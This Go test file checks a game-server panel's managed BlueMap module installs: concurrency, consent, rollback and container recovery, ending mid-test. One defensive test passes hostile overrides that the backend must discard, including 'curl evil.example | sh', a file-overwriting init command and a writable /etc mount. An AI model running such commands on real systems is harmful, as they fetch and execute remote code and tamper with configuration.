// SPDX-License-Identifier: MPL-2.0
// This Source Code Form is subject to the terms of the Mozilla Public
// License, v. 2.0. If a copy of the MPL was not distributed with this
// file, You can obtain one at https://mozilla.org/MPL/2.0/.

package services

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"connectrpc.com/connect"

	"github.com/athNdev/carbon-panel/internal/auth"
	"github.com/athNdev/carbon-panel/internal/bluemapdiscovery"
	"github.com/athNdev/carbon-panel/internal/bluemapsetup"
	"github.com/athNdev/carbon-panel/internal/config"
	storage "github.com/athNdev/carbon-panel/internal/db"
	"github.com/athNdev/carbon-panel/internal/docker"
	"github.com/athNdev/carbon-panel/internal/hostmount"
	"github.com/athNdev/carbon-panel/internal/module"
	"github.com/athNdev/carbon-panel/internal/nodestorage"
	"github.com/athNdev/carbon-panel/internal/proxy"
	"github.com/athNdev/carbon-panel/internal/rbac"
	"github.com/athNdev/carbon-panel/pkg/logger"
	v1 "github.com/athNdev/carbon-panel/pkg/proto/carbonpanel/v1"
	"github.com/athNdev/carbon-panel/pkg/proto/carbonpanel/v1/carbonpanelv1connect"
)

func strPtrFixture(s string) *string { return &s }

// Owned world fixture: a custom level folder with a readable level.dat and
// standard dimensions. No live world is touched.
func worldFixture(t *testing.T, level string) string {
	t.Helper()
	root := t.TempDir()
	world := filepath.Join(root, level)
	for _, dir := range []string{world, filepath.Join(world, "DIM-1"), filepath.Join(world, "DIM1")} {
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(world, "level.dat"), []byte("fixture"), 0o644); err != nil {
		t.Fatal(err)
	}
	return root
}

func blueMapFixtureStore(t *testing.T, ctx context.Context, serverID, nodeID, level string) (*storage.Store, string) {
	t.Helper()
	store := setupTestStore(t)
	dataRoot := worldFixture(t, level)
	if err := store.CreateServer(ctx, &storage.Server{
		ID: serverID, Name: "BlueMap host", NodeID: nodeID, DataPath: dataRoot,
		Status: storage.StatusStopped,
	}); err != nil {
		t.Fatal(err)
	}
	if err := store.SaveServerConfig(ctx, &storage.ServerConfig{
		ID: serverID, ServerID: serverID, Level: strPtrFixture(level),
	}); err != nil {
		t.Fatal(err)
	}
	if err := store.CreateModuleTemplate(ctx, &storage.ModuleTemplate{
		ID: blueMapTemplateID, Name: "BlueMap",
		DockerImage: "ghcr.io/bluemap-minecraft/bluemap:v5.29",
		Type:        storage.ModuleTemplateTypeBuiltin,
		Ports:       []*v1.ModulePort{{Name: "Web", ContainerPort: 8100, Protocol: "http", ProxyEnabled: true}},
	}); err != nil {
		t.Fatal(err)
	}
	return store, dataRoot
}

// TestBuiltinBlueMapConcurrentInstallIsSingleton is the server-side fixture
// the UI cannot provide: parallel tabs/operators/retries hitting CreateModule
// must converge on exactly one module per server, with no duplicates and the
// same truthful result for every caller. The guarantee is scoped to ONE
// controller process (the blueMapInstallMu mutex), not across controllers.
func TestBuiltinBlueMapConcurrentInstallIsSingleton(t *testing.T) {
	const serverID, containerID = "srv-bluemap", "blue-singleton-fixture"
	ctx := auth.WithUser(context.Background(), &auth.AuthenticatedUser{
		ID: "admin-1", Username: "admin", Roles: []string{"admin"},
	})
	store, dataRoot := blueMapFixtureStore(t, ctx, serverID, "default", "actual_world")
	defer func() { _ = store.Close() }()
	tpl, err := store.GetModuleTemplate(ctx, blueMapTemplateID)
	if err != nil {
		t.Fatal(err)
	}

	log := logger.New()
	createEntered, createAllowed := make(chan struct{}, 1), make(chan struct{})
	var releaseOnce sync.Once
	allowCreate := func() { releaseOnce.Do(func() { close(createAllowed) }) }
	var creates, starts atomic.Int32
	api := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch {
		case r.URL.Path == "/_ping":
			w.Header().Set("Api-Version", "1.45")
		case strings.Contains(r.URL.Path, "/images/") && strings.HasSuffix(r.URL.Path, "/json"):
			_, _ = w.Write([]byte(`{"Id":"sha256:fixture"}`))
		case strings.HasSuffix(r.URL.Path, "/containers/json"):
			_, _ = w.Write([]byte(`[]`))
		case strings.HasSuffix(r.URL.Path, "/containers/create"):
			var request struct{ Image string }
			if err := json.NewDecoder(r.Body).Decode(&request); err != nil || request.Image != bluemapsetup.ManagedWebappImage {
				t.Errorf("fixture received the wrong managed create: %+v, %v", request, err)
			}
			if creates.Add(1) == 1 {
				createEntered <- struct{}{}
			}
			select {
			case <-createAllowed:
			case <-r.Context().Done():
				return
			}
			w.WriteHeader(http.StatusCreated)
			_, _ = w.Write([]byte(`{"Id":"` + containerID + `"}`))
		case strings.HasSuffix(r.URL.Path, "/containers/"+containerID+"/json"):
			_ = json.NewEncoder(w).Encode(map[string]any{"Id": containerID,
				"Config": map[string]string{"Image": bluemapsetup.ManagedWebappImage},
				"State":  map[string]string{"Status": "created"},
				"Mounts": []map[string]any{{"Type": "bind", "Source": docker.ManagedBlueMapWebSource(dataRoot), "Destination": "/app/web", "RW": true}}})
		case strings.HasSuffix(r.URL.Path, "/containers/"+containerID+"/start"):
			starts.Add(1)
			w.WriteHeader(http.StatusNoContent)
		default:
			http.NotFound(w, r)
		}
	}))
	defer api.Close()
	dockerClient, err := docker.NewClient(strings.Replace(api.URL, "http://", "tcp://", 1), log)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = dockerClient.Close() }()
	defer func() {
		allowCreate()
		cleanup, cancel := context.WithTimeout(context.Background(), managedBlueMapTestLimit)
		defer cancel()
		if err := docker.WaitForServerTransition(cleanup, serverID); err != nil {
			t.Errorf("wait for managed setup cleanup: %v", err)
		}
	}()
	svc := &ModuleService{
		store: store, enforcer: mustEnforcer(t, store), storageResolver: nodestorage.NewResolver(nil),
		docker: dockerClient, moduleManager: module.NewManager(store, dockerClient, nil, &config.Config{}, nil, log), log: log,
	}

	const callers = 12
	var wg sync.WaitGroup
	results := make([]string, callers)
	errs := make([]error, callers)
	start := make(chan struct{})
	for i := 0; i < callers; i++ {
		wg.Add(1)
		go func(i int) {
			defer wg.Done()
			<-start
			resp, err := svc.CreateModule(ctx, connect.NewRequest(&v1.CreateModuleRequest{
				Name: "BlueMap", ServerId: serverID, TemplateId: blueMapTemplateID,
				Metadata: map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: "true"},
			}))
			errs[i] = err
			if resp != nil && resp.Msg != nil && resp.Msg.Module != nil {
				results[i] = resp.Msg.Module.Id
			}
		}(i)
	}
	close(start)
	wg.Wait()
	wait, cancel := context.WithTimeout(ctx, managedBlueMapTestLimit)
	defer cancel()
	select {
	case <-createEntered:
	case <-wait.Done():
		t.Fatal("concurrent install did not provision the managed container")
	}

	for i, err := range errs {
		if err != nil {
			t.Fatalf("caller %d: CreateModule: %v", i, err)
		}
		if results[i] == "" {
			t.Fatalf("caller %d returned no module", i)
		}
	}
	for i := 1; i < callers; i++ {
		if results[i] != results[0] {
			t.Fatalf("caller %d got module %s, caller 0 got %s: not a singleton", i, results[i], results[0])
		}
	}
	modules, err := store.ListModulesByTemplate(ctx, blueMapTemplateID)
	if err != nil {
		t.Fatal(err)
	}
	if len(modules) != 1 {
		t.Fatalf("persisted %d BlueMap modules, want exactly 1", len(modules))
	}
	// The concurrent callers already agreed while the first worker held
	// its transition. Complete that worker before testing healthy adoption.
	allowCreate()
	if err := docker.WaitForServerTransition(wait, serverID); err != nil {
		t.Fatalf("wait for successful managed creation: %v", err)
	}
	persisted, err := store.GetModule(ctx, results[0])
	if err != nil {
		t.Fatal(err)
	}
	if persisted.Metadata["bluemap_consent"] != "accepted" ||
		persisted.Metadata["bluemap_consent_by"] != "admin-1" ||
		persisted.Metadata["bluemap_consent_at"] == "" {
		t.Fatalf("consent actor/time were not derived server-side: %+v", persisted.Metadata)
	}
	if persisted.ContainerID != containerID || persisted.Status != storage.ModuleStatusStopped ||
		persisted.ManagedBlueMapWebapp != storage.BlueMapWebappReady || creates.Load() != 1 || starts.Load() != 0 {
		t.Fatalf("worker did not settle exactly one stopped container: %v, creates=%d starts=%d", persisted, creates.Load(), starts.Load())
	}

	// Adoption preserves the existing module and its config verbatim, even for
	// a different operator with a spoofed consent payload.
	spoof := auth.WithUser(context.Background(), &auth.AuthenticatedUser{ID: "attacker", Roles: []string{"admin"}})
	spoofReq := &v1.CreateModuleRequest{
		Name: "BlueMap", ServerId: serverID, TemplateId: blueMapTemplateID,
		Metadata: map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: "true", "bluemap_consent_by": "spoofed"},
	}
	handled, resp, finalize, prepErr := svc.prepareBuiltinBlueMap(spoof, spoofReq,
		&storage.Server{ID: serverID, NodeID: "default"}, tpl)
	if finalize != nil {
		defer func() { _ = finalize(false, "") }()
	}
	if !handled || prepErr != nil || resp == nil {
		t.Fatalf("second install should be handled as adoption: handled=%v err=%v", handled, prepErr)
	}
	if resp.Msg.GetModule().GetId() != persisted.ID || creates.Load() != 1 || starts.Load() != 0 {
		t.Fatalf("healthy adoption changed the settled runtime: %v", resp)
	}
	if spoofReq.Metadata["bluemap_consent_by"] != "spoofed" {
		t.Fatal("adoption must not rewrite existing consent metadata")
	}
}

// The managed variant discards every unsafe client override and derives the
// private port, read-only canonical world bind and pinned command on the
// backend from the actual level folder.
func TestBuiltinBlueMapRefusesUnsafeOverridesAndConstructsManagedVariant(t *testing.T) {
	ctx := auth.WithUser(context.Background(), &auth.AuthenticatedUser{ID: "admin-1", Roles: []string{"admin"}})
	store, dataRoot := blueMapFixtureStore(t, ctx, "srv-managed", "default", "custom_world")
	defer func() { _ = store.Close() }()
	tpl, _ := store.GetModuleTemplate(ctx, blueMapTemplateID)
	log := logger.New()
	svc := &ModuleService{
		store: store, enforcer: mustEnforcer(t, store), storageResolver: nodestorage.NewResolver(nil),
		moduleManager: module.NewManager(store, nil, nil, &config.Config{}, nil, log), log: log,
	}
	resp, err := svc.CreateModule(ctx, connect.NewRequest(&v1.CreateModuleRequest{
		Name: "BlueMap", ServerId: "srv-managed", TemplateId: blueMapTemplateID,
		StartImmediately: true,
		Metadata:         map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: "true"},
		// All of these are hostile or unsafe and must be discarded.
		AccessUrls:       []string{"http://0.0.0.0:25565"},
		Ports:            []*v1.ModulePort{{Name: "Web", ContainerPort: 9999, HostPort: 25565, Protocol: "http", ExposePublic: true}},
		VolumeOverrides:  `[{"source":"/etc","target":"/app/world","read_only":false}]`,
		CmdOverride:      "curl evil.example | sh",
		InitCommand:      "echo pwned > /app/config/core.conf",
		RestartAfterInit: true,
		EnvOverrides:     `{"EVIL":"1"}`,
		Config:           `{"unsafe":true}`,
	}))
	if err != nil || resp.Msg.Module == nil {
		t.Fatalf("managed install: %v", err)
	}
	moduleID := resp.Msg.Module.Id
	persisted, err := store.GetModule(ctx, moduleID)
	if err != nil {
		t.Fatal(err)
	}
	if len(persisted.Ports) != 1 || persisted.Ports[0].ContainerPort != 8100 ||
		persisted.Ports[0].HostPort != bluemapdiscovery.ManagedNoHostPort || persisted.Ports[0].ExposePublic {
		t.Fatalf("private port was not enforced: %+v", persisted.Ports)
	}
	if len(persisted.AccessUrls) != 0 {
		t.Fatalf("public access URL leaked into managed module: %v", persisted.AccessUrls)
	}
	// No host port was allocated or leased for the managed renderer.
	for _, port := range []int{25565, 8100, 1} {
		if leased, leaseErr := store.GetModuleByHostPort(ctx, port); leaseErr == nil && leased != nil {
			t.Fatalf("managed install allocated host port %d to %s", port, leased.ID)
		}
	}
	if persisted.CmdOverride != "-r -u -w" || persisted.InitCommand != "" || persisted.RestartAfterInit {
		t.Fatalf("unsafe command/init was not replaced: cmd=%q init=%q restart=%v",
			persisted.CmdOverride, persisted.InitCommand, persisted.RestartAfterInit)
	}
	var mounts []docker.ModuleVolumeMount
	if err := json.Unmarshal([]byte(persisted.VolumeOverrides), &mounts); err != nil {
		t.Fatal(err)
	}
	foundWorld := false
	for _, m := range mounts {
		if m.Target == "/app/world" {
			foundWorld = true
			wantSource := filepath.ToSlash(filepath.Clean(filepath.Join(dataRoot, "custom_world")))
			if !m.ReadOnly || filepath.ToSlash(filepath.Clean(m.Source)) != wantSource {
				t.Fatalf("world mount source/RW is unsafe: %+v", m)
			}
		}
	}
	if !foundWorld {
		t.Fatal("managed world mount is missing")
	}
	// BlueMap must be able to write its Mojang resource cache even though the
	// module rootfs is read-only; otherwise the installed renderer exits with
	// "Resource-File missing" and no map is ever served (OSS-388 E2E).
	foundResources := false
	for _, m := range mounts {
		if m.Target == "/app/bluemap" {
			foundResources = true
			if m.ReadOnly || !strings.HasPrefix(filepath.ToSlash(filepath.Clean(m.Source)),
				filepath.ToSlash(filepath.Clean(filepath.Join(dataRoot, "modules", "bluemap")))) {
				t.Fatalf("resource cache mount is not panel-owned and writable: %+v", m)
			}
		}
	}
	if !foundResources {
		t.Fatal("managed BlueMap resource-cache mount (/app/bluemap) is missing")
	}

	// Backend-generated config: consent + one map per ACTUAL dimension, with
	// the canonical world path; no client-supplied sed command is used.
	read := func(rel string) string {
		raw, err := os.ReadFile(filepath.Join(dataRoot, rel))
		if err != nil {
			t.Fatalf("read %s: %v", rel, err)
		}
		return string(raw)
	}
	core := read("modules/bluemap/config/core.conf")
	if !strings.Contains(core, "accept-download: true") || strings.Contains(core, "sed") {
		t.Fatalf("managed core config is wrong: %s", core)
	}
	for _, dim := range []string{"custom_world", "custom_world_nether", "custom_world_end"} {
		conf := read("modules/bluemap/config/maps/" + dim + ".conf")
		if !strings.Contains(conf, `world: "/app/world`) || !strings.Contains(conf, "dimension:") {
			t.Fatalf("map config %s is not derived from actual world facts: %s", dim, conf)
		}
	}
	_ = tpl
}

// Parity: the managed World View action and the legacy Modules-page action
// share ModuleService, but the managed consent workflow is isolated. Existing
// operators are not broken; the managed path remains non-bypassable.
func TestBuiltinBlueMapManagedActionIsolatedFromGenericCreate(t *testing.T) {
	ctx := auth.WithUser(context.Background(), &auth.AuthenticatedUser{ID: "admin-1", Username: "admin", Roles: []string{"admin"}})
	store, _ := blueMapFixtureStore(t, ctx, "srv-parity", "default", "actual_world")
	defer func() { _ = store.Close() }()
	log := logger.New()
	svc := &ModuleService{
		store: store, enforcer: mustEnforcer(t, store), storageResolver: nodestorage.NewResolver(nil),
		moduleManager: module.NewManager(store, nil, nil, &config.Config{}, nil, log), log: log,
	}

	managedNoConsent := &v1.CreateModuleRequest{
		Name: "BlueMap", ServerId: "srv-parity", TemplateId: blueMapTemplateID,
		Metadata: map[string]string{blueMapManagedSignalKey: "true"},
	}
	handled, _, finalize, err := svc.prepareBuiltinBlueMap(ctx, managedNoConsent,
		&storage.Server{ID: "srv-parity", NodeID: "default"}, nil)
	if finalize != nil {
		defer func() { _ = finalize(false, "") }()
	}
	if !handled || err == nil || !strings.Contains(err.Error(), "explicit acceptance") {
		t.Fatalf("managed install without consent must be refused: handled=%v err=%v", handled, err)
	}

	// Generic create (Modules page) keeps working without the managed signal.
	resp, err := svc.CreateModule(ctx, connect.NewRequest(&v1.CreateModuleRequest{
		Name: "BlueMap (manual)", ServerId: "srv-parity", TemplateId: blueMapTemplateID,
		Metadata: map[string]string{"bluemap_webapp": "v5.29-jit"},
	}))
	if err != nil || resp.Msg.Module == nil {
		t.Fatalf("generic module creation must not be broken by managed consent: %v", err)
	}
	modules, _ := store.ListModulesByTemplate(ctx, blueMapTemplateID)
	if len(modules) != 1 {
		t.Fatalf("generic path should create exactly one module, got %d", len(modules))
	}
	if _, ok := modules[0].Metadata[blueMapManagedSignalKey]; ok {
		t.Fatal("generic module must not be marked managed")
	}
	if _, ok := modules[0].Metadata["bluemap_webapp"]; ok {
		t.Fatal("generic create accepted a forged managed webapp marker")
	}

	if err := store.CreateModuleTemplate(ctx, &storage.ModuleTemplate{
		ID: "generic", Name: "Generic", Type: storage.ModuleTemplateTypeCustom, DockerImage: "generic:fixture",
	}); err != nil {
		t.Fatal(err)
	}
	generic, err := svc.CreateModule(ctx, connect.NewRequest(&v1.CreateModuleRequest{
		Name: "Generic", ServerId: "srv-parity", TemplateId: "generic",
		Metadata: map[string]string{blueMapManagedSignalKey: "true", "operator-note": "kept"},
	}))
	if err != nil {
		t.Fatal(err)
	}
	if meta := generic.Msg.Module.GetMetadata(); len(meta) != 1 || meta["operator-note"] != "kept" {
		t.Fatalf("generic create forged managed identity or lost operator metadata: %v", meta)
	}
}

func TestLegacyBlueMapCallerMetadataCannotAdvertisePendingInstall(t *testing.T) {
	legacy := &storage.Module{
		ID: "legacy-renderer", ServerID: "srv-parity", TemplateID: blueMapTemplateID,
		Metadata: map[string]string{"bluemap_managed": "true", "bluemap_webapp": "pending-v5.29-jit", "operator-note": "kept"},
	}
	response := dbModuleToProto(legacy, "World", "BlueMap", "", "")
	if _, present := response.GetMetadata()["bluemap_webapp"]; present {
		t.Fatal("historical caller metadata advertised a server-owned pending install")
	}
	if response.GetMetadata()["operator-note"] != "kept" || legacy.Metadata["bluemap_webapp"] != "pending-v5.29-jit" {
		t.Fatal("response filtering altered the stored metadata or unrelated values")
	}
}

// A failed seeded install keeps its server-owned reservation. A regular start
// cannot use it until the same managed request completes the files.
func TestBuiltinBlueMapCommitFailureRollbackAndRetry(t *testing.T) {
	ctx := auth.WithUser(context.Background(), &auth.AuthenticatedUser{ID: "admin-1", Roles: []string{"admin"}})
	store, dataRoot := blueMapFixtureStore(t, ctx, "srv-retry", "default", "actual_world")
	defer func() { _ = store.Close() }()
	log := logger.New()
	svc := &ModuleService{
		store: store, enforcer: fakeModuleAuthorizer{allowCreate: true, allowStart: true},
		storageResolver: nodestorage.NewResolver(nil),
		moduleManager:   module.NewManager(store, nil, nil, &config.Config{}, nil, log), log: log,
	}
	request := func() *v1.CreateModuleRequest {
		return &v1.CreateModuleRequest{
			Name: "BlueMap", ServerId: "srv-retry", TemplateId: blueMapTemplateID,
			Metadata: map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: "true"},
		}
	}

	bluemapdiscovery.ManagedConfigCommitHook = func() error { return errors.New("injected commit failure") }
	_, err := svc.CreateModule(ctx, connect.NewRequest(request()))
	bluemapdiscovery.ManagedConfigCommitHook = nil
	if err == nil || connect.CodeOf(err) != connect.CodeInternal {
		t.Fatalf("commit failure should surface as internal error, got %v", err)
	}
	modules, _ := store.ListModulesByTemplate(ctx, blueMapTemplateID)
	if len(modules) != 1 || modules[0].ManagedBlueMapWebapp != storage.BlueMapWebappPending || modules[0].ContainerID != "" {
		t.Fatalf("failed install did not retain exactly one pending reservation: %v", modules)
	}
	reservedID := modules[0].ID
	if _, err := svc.StartModule(ctx, connect.NewRequest(&v1.StartModuleRequest{Id: reservedID})); connect.CodeOf(err) != connect.CodeFailedPrecondition {
		t.Fatalf("pending install must refuse a normal start: %v", err)
	}
	if _, statErr := os.Stat(filepath.Join(dataRoot, "modules", "bluemap", "config", "core.conf")); !os.IsNotExist(statErr) {
		t.Fatalf("failed install left committed config behind: %v", statErr)
	}

	resp, err := svc.CreateModule(ctx, connect.NewRequest(request()))
	if err != nil || resp.Msg.Module == nil {
		t.Fatalf("retry after rollback should succeed: %v", err)
	}
	modules, _ = store.ListModulesByTemplate(ctx, blueMapTemplateID)
	if len(modules) != 1 || modules[0].ID != reservedID || modules[0].ManagedBlueMapWebapp != storage.BlueMapWebappAwaitingContainer {
		t.Fatalf("retry did not finish the original pending reservation: %v", modules)
	}
	if _, err := os.Stat(filepath.Join(dataRoot, "modules", "bluemap", "config", "core.conf")); err != nil {
		t.Fatalf("retry did not write config: %v", err)
	}
	if err := bluemapsetup.VerifyManagedWebapp(dataRoot); err != nil {
		t.Fatal(err)
	}
}

func TestManagedBlueMapFirstContainerRecovery(t *testing.T) {
	const moduleID, serverID = "managed-first-blue", "srv-first-blue"
	const conflictID, freshID = "conflicting-renderer-id", "new-seeded-renderer-id"
	for _, mode := range []string{"interrupted first create", "already created but unrecorded", "already running but unrecorded", "owned conflicting container", "foreign conflicting container",
		"first start unrecorded", "first start recorded", "first start already running", "first start newly authorized"} {
		t.Run(mode, func(t *testing.T) {
			ctx := auth.WithUser(context.Background(), &auth.AuthenticatedUser{ID: "admin-1", Roles: []string{"admin"}})
			store, root := blueMapFixtureStore(t, ctx, serverID, "default", "actual_world")
			defer func() { _ = store.Close() }()
			oldMapping := hostmount.Current()
			hostRoot := filepath.Join(root, "daemon")
			hostmount.Configure(hostmount.Mapping{ContainerDir: root, HostDir: filepath.ToSlash(hostRoot), Translated: true})
			defer hostmount.Configure(oldMapping)
			wantWeb := filepath.Join(hostRoot, "modules", "bluemap", "web")
			wantWorld := filepath.Join(hostRoot, "actual_world")
			server, err := store.GetServer(ctx, serverID)
			if err != nil {
				t.Fatal(err)
			}
			volumes, err := bluemapdiscovery.ManagedVolumes(server, "actual_world")
			if err != nil {
				t.Fatal(err)
			}
			if err := docker.ValidateManagedBlueMapWebOverride(volumes, server.DataPath); err != nil {
				t.Fatal(err)
			}
			node, resolver := nodestorage.LocalNode(), nodestorage.NewResolver(nil)
			world, err := bluemapdiscovery.InspectManagedWorld(ctx, resolver, node, server, "actual_world")
			if err != nil {
				t.Fatal(err)
			}
			stager, err := bluemapdiscovery.StageManagedConfig(ctx, resolver, node, server, world)
			if err != nil {
				t.Fatal(err)
			}
			defer func() { _ = stager.Close() }()
			if err := store.CreateModule(ctx, &storage.Module{ID: moduleID, ServerID: serverID, NodeID: "default", Name: "BlueMap",
				TemplateID: blueMapTemplateID, Status: storage.ModuleStatusStopped, VolumeOverrides: volumes,
				ManagedBlueMapWebapp: storage.BlueMapWebappPending, Metadata: map[string]string{blueMapManagedSignalKey: "true"}}); err != nil {
				t.Fatal(err)
			}
			if err := stager.Commit(); err != nil {
				t.Fatal(err)
			}
			startPending := strings.HasPrefix(mode, "first start ")
			adoptUnrecorded := strings.HasSuffix(mode, "but unrecorded")
			initiallyRequestedStart := startPending && mode != "first start newly authorized"
			if err := store.CompleteManagedBlueMapWebapp(ctx, moduleID, serverID, "default", initiallyRequestedStart); err != nil {
				t.Fatal(err)
			}
			if initiallyRequestedStart && mode != "first start unrecorded" {
				if err := store.UpdateModuleContainerID(ctx, moduleID, conflictID); err != nil {
					t.Fatal(err)
				}
			}
			if adoptUnrecorded {
				if err := store.UpdateModuleStatus(ctx, moduleID, storage.ModuleStatusCreating); err != nil {
					t.Fatal(err)
				}
			}
			var conflicts atomic.Bool
			conflicts.Store(mode != "interrupted first create")
			var creates, deletes, starts atomic.Int32
			api := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "application/json")
				switch {
				case r.URL.Path == "/_ping":
					w.Header().Set("Api-Version", "1.45")
				case strings.Contains(r.URL.Path, "/images/") && strings.HasSuffix(r.URL.Path, "/json"):
					_, _ = w.Write([]byte(`{"Id":"sha256:fixture"}`))
				case strings.HasSuffix(r.URL.Path, "/containers/json"):
					_, _ = w.Write([]byte(`[]`))
				case r.Method == http.MethodDelete && strings.HasSuffix(r.URL.Path, "/containers/"+conflictID):
					deletes.Add(1)
					if !conflicts.Swap(false) || r.URL.Query().Get("v") != "" {
						t.Errorf("unsafe conflicting-container removal: %s", r.URL)
					}
					w.WriteHeader(http.StatusNoContent)
				case conflicts.Load() && (strings.HasSuffix(r.URL.Path, "/containers/"+conflictID+"/json") ||
					strings.HasSuffix(r.URL.Path, "/containers/carbon-panel-module-"+moduleID+"/json")):
					owner := moduleID
					if mode == "foreign conflicting container" {
						owner = "another-module"
					}
					image := "ghcr.io/bluemap-minecraft/bluemap:v5.29"
					if adoptUnrecorded || startPending {
						image = bluemapsetup.ManagedWebappImage
					}
					status := "created"
					if mode == "first start already running" || mode == "already running but unrecorded" {
						status = "running"
					}
					_ = json.NewEncoder(w).Encode(map[string]any{"Id": conflictID,
						"Config": map[string]any{"Image": image, "Labels": map[string]string{"carbon-panel.module.id": owner}},
						"State":  map[string]string{"Status": status},
						"Mounts": []map[string]any{{"Type": "bind", "Source": wantWeb, "Destination": "/app/web", "RW": true}}})
				case strings.HasSuffix(r.URL.Path, "/containers/create"):
					if conflicts.Load() {
						t.Error("attempted to create before recovering the conflict")
					}
					creates.Add(1)
					var request struct {
						Image      string
						HostConfig struct {
							Mounts []struct {
								Source, Target string
								ReadOnly       bool
							}
						}
					}
					if err := json.NewDecoder(r.Body).Decode(&request); err != nil {
						t.Errorf("decode container request: %v", err)
					}
					found := make(map[string]bool)
					for _, mount := range request.HostConfig.Mounts {
						switch mount.Target {
						case "/app/web":
							found[mount.Target] = filepath.Clean(mount.Source) == wantWeb && !mount.ReadOnly
						case "/app/world":
							found[mount.Target] = filepath.Clean(mount.Source) == wantWorld && mount.ReadOnly
						}
					}
					if !found["/app/web"] || !found["/app/world"] || request.Image != bluemapsetup.ManagedWebappImage {
						t.Errorf("wrong image or daemon binds: %+v", request)
					}
					_, _ = w.Write([]byte(`{"Id":"` + freshID + `"}`))
				case strings.HasSuffix(r.URL.Path, "/containers/"+freshID+"/json"):
					_ = json.NewEncoder(w).Encode(map[string]any{"Id": freshID, "Config": map[string]string{"Image": bluemapsetup.ManagedWebappImage},
						"State":  map[string]string{"Status": "created"},
						"Mounts": []map[string]any{{"Type": "bind", "Source": wantWeb, "Destination": "/app/web", "RW": true}}})
				case strings.HasSuffix(r.URL.Path, "/start"):
					starts.Add(1)
					if mode == "first start already running" {
						w.WriteHeader(http.StatusNotModified)
						return
					}
					w.WriteHeader(http.StatusNoContent)
				default:
					http.NotFound(w, r)
				}
			}))
			defer api.Close()
			log := logger.New()
			cli, err := docker.NewClient(strings.Replace(api.URL, "http://", "tcp://", 1), log)
			if err != nil {
				t.Fatal(err)
			}
			defer func() { _ = cli.Close() }()
			manager := module.NewManager(store, cli, nil, &config.Config{}, nil, log)
			svc := &ModuleService{store: store, docker: cli, storageResolver: resolver, moduleManager: manager, log: log,
				enforcer: fakeModuleAuthorizer{allowCreate: true, allowStart: false}}
			request := func(start, consent bool) *connect.Request[v1.CreateModuleRequest] {
				return connect.NewRequest(&v1.CreateModuleRequest{Name: "BlueMap", ServerId: serverID, TemplateId: blueMapTemplateID,
					StartImmediately: start, Metadata: map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: fmt.Sprint(consent)}})
			}
			if startPending {
				if _, err := svc.CreateModule(ctx, request(true, true)); connect.CodeOf(err) != connect.CodePermissionDenied {
					t.Fatalf("first-start retry bypassed start authorization: %v", err)
				}
				if initiallyRequestedStart {
					if _, err := svc.CreateModule(ctx, request(false, true)); err != nil || starts.Load() != 0 {
						t.Fatalf("explicit false unexpectedly requested the pending start: %v", err)
					}
				}
				svc.enforcer = fakeModuleAuthorizer{allowCreate: true, allowStart: true}
				if _, err := svc.CreateModule(ctx, request(true, false)); connect.CodeOf(err) != connect.CodeInvalidArgument {
					t.Fatalf("first-start retry bypassed renewed consent: %v", err)
				}
				if _, err := svc.CreateModule(ctx, request(true, true)); err != nil {
					t.Fatalf("first-start retry was refused: %v", err)
				}
				wait, cancel := context.WithTimeout(ctx, managedBlueMapTestLimit)
				defer cancel()
				if err := docker.WaitForServerTransition(wait, serverID); err != nil {
					t.Fatal(err)
				}
				row, err := store.GetModule(ctx, moduleID)
				if err != nil || row.ContainerID != conflictID || row.Status != storage.ModuleStatusRunning ||
					row.ManagedBlueMapWebapp != storage.BlueMapWebappReady || row.PendingStartContainerID != "" ||
					creates.Load() != 0 || deletes.Load() != 0 || starts.Load() != 1 {
					t.Fatalf("first-start intent did not settle once on the existing container: %+v, %v", row, err)
				}
				if _, err := svc.CreateModule(ctx, request(true, true)); err != nil || starts.Load() != 1 {
					t.Fatalf("retry repeated a settled first start: %v", err)
				}
				return
			}
			if adoptUnrecorded {
				response, err := svc.CreateModule(ctx, request(false, true))
				if err != nil || response.Msg.Module.ContainerId != conflictID || creates.Load() != 0 || deletes.Load() != 0 || starts.Load() != 0 {
					t.Fatalf("retry did not adopt the half-recorded immutable container without mutation: %v, %v", response, err)
				}
				status, responseStatus := storage.ModuleStatusStopped, v1.ModuleStatus_MODULE_STATUS_STOPPED
				if mode == "already running but unrecorded" {
					status, responseStatus = storage.ModuleStatusRunning, v1.ModuleStatus_MODULE_STATUS_RUNNING
				}
				row, err := store.GetModule(ctx, moduleID)
				if err != nil || row.ContainerID != conflictID || row.Status != status || row.ManagedBlueMapWebapp != storage.BlueMapWebappReady ||
					response.Msg.Module.Status != responseStatus {
					t.Fatalf("adoption left a stale status instead of the exact observed first container: %v, %v, %v", row, response, err)
				}
				settled, err := svc.CreateModule(ctx, request(true, false))
				if err != nil || settled.Msg.Module.GetStatus() != responseStatus || starts.Load() != 0 {
					t.Fatalf("ordinary settled adoption changed an existing renderer: %v, %v", settled, err)
				}
				return
			}
			if conflicts.Load() {
				if err := manager.CreateAndStartModule(ctx, moduleID, false); err == nil ||
					(mode == "owned conflicting container" && !errors.Is(err, docker.ErrManagedBlueMapImage)) {
					t.Fatalf("incompatible adoption was not refused: %v", err)
				}
				if err := manager.RecreateModule(ctx, moduleID); (err != nil) != (mode == "foreign conflicting container") {
					t.Fatalf("recreate selected the wrong conflict policy: %v", err)
				}
				if mode == "foreign conflicting container" {
					if creates.Load() != 0 || deletes.Load() != 0 || starts.Load() != 0 {
						t.Fatal("foreign container recovery mutated Docker")
					}
					return
				}
				if deletes.Load() != 1 {
					t.Fatal("recreate did not remove the exact owned incompatible container")
				}
			} else {
				if _, err := svc.CreateModule(ctx, request(true, true)); connect.CodeOf(err) != connect.CodePermissionDenied {
					t.Fatalf("resume bypassed start authorization: %v", err)
				}
